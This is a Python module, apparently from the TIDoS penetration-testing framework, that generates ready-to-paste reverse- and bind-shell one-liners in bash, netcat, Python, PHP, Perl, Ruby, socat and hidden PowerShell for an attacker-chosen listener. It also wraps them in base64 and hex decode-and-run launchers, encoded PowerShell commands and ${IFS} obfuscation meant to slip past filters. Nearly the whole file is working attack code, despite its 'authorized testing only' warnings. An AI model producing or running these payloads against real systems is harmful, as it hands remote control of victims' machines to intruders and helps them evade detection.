#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
#-:-:-:-:-:-:-:-:-:-:-:-:#
#    TIDoS Framework     #
#-:-:-:-:-:-:-:-:-:-:-:-:#

# This module requires TIDoS Framework
# https://github.com/0xInfection/TIDoS-Framework

"""Reverse / bind shell one-liner generator for authorized post-exploitation."""

from __future__ import annotations

import base64
import os
from urllib.parse import quote

from core.methods import modkit as kit
from core.methods.print import title

info = ("Generates ready-to-paste reverse- or bind-shell one-liners across many languages "
        "(bash, nc, python3, php, perl, ruby, socat and PowerShell) for a given LHOST/LPORT, "
        "and saves them under tmp/logs/<host>-logs/. Set TYPE=bind for a listener on the "
        "target instead of a call-back. ENCODE wraps each payload for transport (base64 / hex / "
        "url; the PowerShell payload uses the native -EncodedCommand), and OBFUSCATE=y applies "
        "quote-aware ${IFS} space substitution. This only generates payloads -- nothing is sent "
        "to any target. Use it only against systems you are authorized to test.")
searchinfo = "Reverse-shell generator"
properties = {
    "LHOST": ["Your listener IP/host for a reverse shell (required for TYPE=reverse)", ""],
    "LPORT": ["Listener port (default 4444)", ""],
    "TYPE": ["reverse (call back to you) or bind (listen on the target) -- default reverse", ""],
    "SHELL": ["Shell to spawn on the target (default /bin/sh)", ""],
    "ENCODE": ["Transport encoding: none, base64, hex or url (default none)", ""],
    "OBFUSCATE": ["Apply ${IFS} space obfuscation to shell payloads: y/n (default n)", ""],
}


def ps_script(lhost: str, lport) -> str:
    """The raw PowerShell reverse-shell script (no launcher), for -EncodedCommand."""
    return (f"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
            "$st=$c.GetStream();[byte[]]$b=0..65535|%{0};"
            "while(($i=$st.Read($b,0,$b.Length)) -ne 0)"
            "{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);"
            "$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';"
            "$sby=([text.encoding]::ASCII).GetBytes($sb2);"
            "$st.Write($sby,0,$sby.Length);$st.Flush()}")


def reverse_payloads(lhost: str, lport, shell: str = "/bin/sh") -> list[tuple[str, str]]:
    h, p, s = lhost, lport, shell
    return [
        # /dev/tcp and >& are bash-only, so this one is always bash regardless of SHELL.
        ("bash /dev/tcp", f"bash -i >& /dev/tcp/{h}/{p} 0>&1"),
        ("bash (fd 5)", f"bash -i 5<> /dev/tcp/{h}/{p} 0<&5 1>&5 2>&5"),
        ("nc -e", f"nc {h} {p} -e {s}"),
        ("nc (mkfifo)",
         f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{s} -i 2>&1|nc {h} {p} >/tmp/f"),
        ("python3",
         "python3 -c 'import socket,subprocess,os;"
         f's=socket.socket();s.connect(("{h}",{p}));'
         "[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
         f'subprocess.call(["{s}","-i"])\''),
        ("php",
         f'php -r \'$s=fsockopen("{h}",{p});exec("{s} -i <&3 >&3 2>&3");\''),
        ("perl",
         f'perl -e \'use Socket;$i="{h}";$p={p};'
         'socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));'
         'if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");'
         f'open(STDOUT,">&S");open(STDERR,">&S");exec("{s} -i");}};\''),
        ("ruby",
         f'ruby -rsocket -e\'f=TCPSocket.open("{h}",{p}).to_i;'
         f'exec sprintf("{s} -i <&%d >&%d 2>&%d",f,f,f)\''),
        ("socat",
         f"socat TCP:{h}:{p} EXEC:{s},pty,stderr,setsid,sigint,sane"),
        ("powershell",
         "powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
         f"\"{ps_script(h, p)}\""),
    ]


def bind_payloads(lport, shell: str = "/bin/sh") -> list[tuple[str, str]]:
    p, s = lport, shell
    return [
        ("nc -e", f"nc -lvp {p} -e {s}"),
        ("nc (mkfifo)",
         f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{s} -i 2>&1|nc -lvp {p} >/tmp/f"),
        ("python3",
         "python3 -c 'import socket,subprocess,os;s=socket.socket();"
         "s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);"
         f's.bind(("0.0.0.0",{p}));s.listen(1);c,a=s.accept();'
         "[os.dup2(c.fileno(),fd) for fd in (0,1,2)];"
         f'subprocess.call(["{s}","-i"])\''),
        ("socat",
         f"socat TCP-LISTEN:{p},reuseaddr,fork EXEC:{s},pty,stderr,setsid,sigint,sane"),
    ]


def _port(raw: str) -> int | None:
    try:
        port = int(raw)
    except ValueError:
        return None
    return port if 1 <= port <= 65535 else None


# --------------------------------------------------------------------------
# transport encodings and obfuscation
# --------------------------------------------------------------------------

ENCODINGS = ("none", "base64", "hex", "url")


def b64_wrap(payload: str, interp: str = "sh") -> str:
    """Base64 the one-liner and decode-and-run it on the target."""
    blob = base64.b64encode(payload.encode()).decode()
    return f"echo {blob}|base64 -d|{interp}"


def hex_wrap(payload: str, interp: str = "sh") -> str:
    """Hex-encode the one-liner and decode-and-run it on the target."""
    return f"echo {payload.encode().hex()}|xxd -r -p|{interp}"


def url_wrap(payload: str) -> str:
    """Percent-encode the one-liner (e.g. for delivery through an HTTP parameter)."""
    return quote(payload, safe="")


def ps_encoded(script: str) -> str:
    """A PowerShell script as its native -EncodedCommand (UTF-16LE Base64) launcher."""
    blob = base64.b64encode(script.encode("utf-16-le")).decode()
    return f"powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {blob}"


def ifs_obfuscate(payload: str) -> str:
    """Replace unquoted spaces with ${IFS}, leaving quoted strings intact so the
    payload still parses. Light obfuscation -- test before relying on it."""
    out, in_single, in_double = [], False, False
    for ch in payload:
        if ch == "'" and not in_double:
            in_single = not in_single
        elif ch == '"' and not in_single:
            in_double = not in_double
        if ch == " " and not in_single and not in_double:
            out.append("${IFS}")
        else:
            out.append(ch)
    return "".join(out)


def transform(label: str, payload: str, lhost: str, lport,
              encode: str = "none", obfuscate: bool = False) -> str:
    """Apply obfuscation then the chosen transport encoding to one payload.
    PowerShell gets its native -EncodedCommand for base64 and is left out of the
    shell-only ${IFS}/hex transforms."""
    is_ps = label == "powershell"
    # bash-only payloads must be decoded-and-run by bash, not the /bin/sh default.
    interp = "bash" if label.startswith("bash") else "sh"
    out = payload
    if obfuscate and not is_ps:
        out = ifs_obfuscate(out)
    if encode == "base64":
        out = ps_encoded(ps_script(lhost, lport)) if is_ps else b64_wrap(out, interp)
    elif encode == "hex" and not is_ps:
        out = hex_wrap(out, interp)
    elif encode == "url":
        out = url_wrap(out)
    return out


def banner():
    print("""
   .---.
   |[o]|   {}
   |_._|   {}
   |   |
   '---'
""".format(title("Rev"), title("Shell")))


def revshell(web):
    banner()
    # Don't auto-fire during run-all / Auto-Awesome unless the operator has
    # configured a listener (LHOST); reverse is the default shell type.
    if kit.auto_skip("reverse/bind shell payload generation", properties, "LHOST"):
        return
    kind = (kit.option(properties, "TYPE", "Shell type (reverse/bind)", "reverse") or "reverse").lower()
    if kind not in ("reverse", "bind"):
        kit.bad(f"Unknown TYPE '{kind}'. Choose 'reverse' or 'bind'.")
        return
    port = _port(kit.option(properties, "LPORT", "Listener port", "4444") or "4444")
    if port is None:
        kit.bad("LPORT must be a port number between 1 and 65535.")
        return
    shell = kit.option(properties, "SHELL", "Shell to spawn", "/bin/sh") or "/bin/sh"
    encode = (kit.option(properties, "ENCODE", "Transport encoding (none/base64/hex/url)",
                         "none") or "none").lower()
    if encode not in ENCODINGS:
        kit.bad(f"Unknown ENCODE '{encode}'. Choose one of: {', '.join(ENCODINGS)}.")
        return
    obfuscate = kit.option(properties, "OBFUSCATE", "Obfuscate with ${IFS}? (y/n)",
                           "n").lower().startswith("y")

    lhost = ""
    if kind == "reverse":
        lhost = kit.option(properties, "LHOST", "Your listener IP/host", "").strip()
        if not lhost:
            kit.bad("LHOST is required for a reverse shell. Set LHOST=<your-ip>.")
            return
        payloads = reverse_payloads(lhost, port, shell)
        listener = f"nc -lvnp {port}"
    else:
        payloads = bind_payloads(port, shell)
        listener = f"nc -nv <target-ip> {port}"

    rendered = [(label, transform(label, payload, lhost, port, encode, obfuscate))
                for label, payload in payloads]

    mode = []
    if obfuscate:
        mode.append("${IFS}-obfuscated")
    if encode != "none":
        mode.append(f"{encode}-encoded")
    suffix = f" [{', '.join(mode)}]" if mode else ""
    kit.good(f"{kind.capitalize()} shell payloads (port {port}, {shell}){suffix}:")
    for label, payload in rendered:
        kit.found(label, payload)
    kit.found("Listener", listener)
    if encode != "none" or obfuscate:
        kit.info("Transforms are best-effort -- verify each payload before using it.")

    header = (f"# {kind} shell payloads{suffix} -- authorized testing only\n"
              f"# listener: {listener}\n\n")
    text = header + "\n".join(f"# {label}\n{payload}\n" for label, payload in rendered)
    path = os.path.join(kit.logdir(web), "revshell.txt")
    try:
        with open(path, "w") as fh:
            fh.write(text)
        os.chmod(path, 0o600)
        kit.good(f"Saved to {path}")
    except OSError as e:
        kit.warn(f"Could not save the payloads: {e}")

    kit.warn("Use these only against systems you are authorized to test.")


def attack(web):
    revshell(web)
